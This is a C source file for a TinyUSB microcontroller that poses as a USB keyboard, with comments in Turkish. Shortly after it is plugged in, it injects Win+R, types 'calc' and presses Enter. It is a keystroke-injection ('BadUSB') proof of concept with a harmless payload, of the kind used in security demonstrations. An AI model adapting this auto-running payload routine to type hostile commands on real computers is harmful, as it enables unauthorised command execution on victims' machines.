#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include "bsp/board_api.h"
#include "tusb.h"
#include "usb_descriptors.h"

void send_key(uint8_t modifier, uint8_t keycode)
{
    uint8_t keycode_array[6] = {0};
    keycode_array[0] = keycode;

    // 1. Tusa bas
    tud_hid_keyboard_report(REPORT_ID_KEYBOARD, modifier, keycode_array);

    uint32_t start = board_millis();
    while (board_millis() - start < 10)
    {
        tud_task();
    }

    // 2. Tusu birak
    tud_hid_keyboard_report(REPORT_ID_KEYBOARD, 0, NULL);

    start = board_millis();
    while (board_millis() - start < 10)
    {
        tud_task();
    }
}

void run_payload(void)
{
    // WIN + R CALISTIR PENCERESI
    send_key(KEYBOARD_MODIFIER_LEFTGUI, HID_KEY_R);

    // PENCERENIN ACILMASINI 500 MS (0.5 SN) BEKLEME
    uint32_t start = board_millis();
    while (board_millis() - start < 500)
    {
        tud_task();
    }

    // CALCULATOR ACMA
    send_key(0, HID_KEY_C);
    send_key(0, HID_KEY_A);
    send_key(0, HID_KEY_L);
    send_key(0, HID_KEY_C);
    send_key(0, HID_KEY_ENTER);
}

int main(void)
{
    board_init();
    tusb_init();

    bool payload_executed = false;
    uint32_t start_time = board_millis();

    while (1)
    {
        tud_task();

        if (tud_mounted() && !payload_executed && (board_millis() - start_time > 1500))
        {
            run_payload();
            payload_executed = true;
        }
    }
    return 0;
}

uint16_t tud_hid_get_report_cb(uint8_t instance, uint8_t report_id, hid_report_type_t report_type, uint8_t* buffer, uint16_t reqlen)
{
    (void) instance; (void) report_id; (void) report_type; (void) buffer; (void) reqlen;
    return 0;
}

void tud_hid_set_report_cb(uint8_t instance, uint8_t report_id, hid_report_type_t report_type, uint8_t const* buffer, uint16_t bufsize)
{
    (void) instance; (void) report_id; (void) report_type; (void) buffer; (void) bufsize;
}
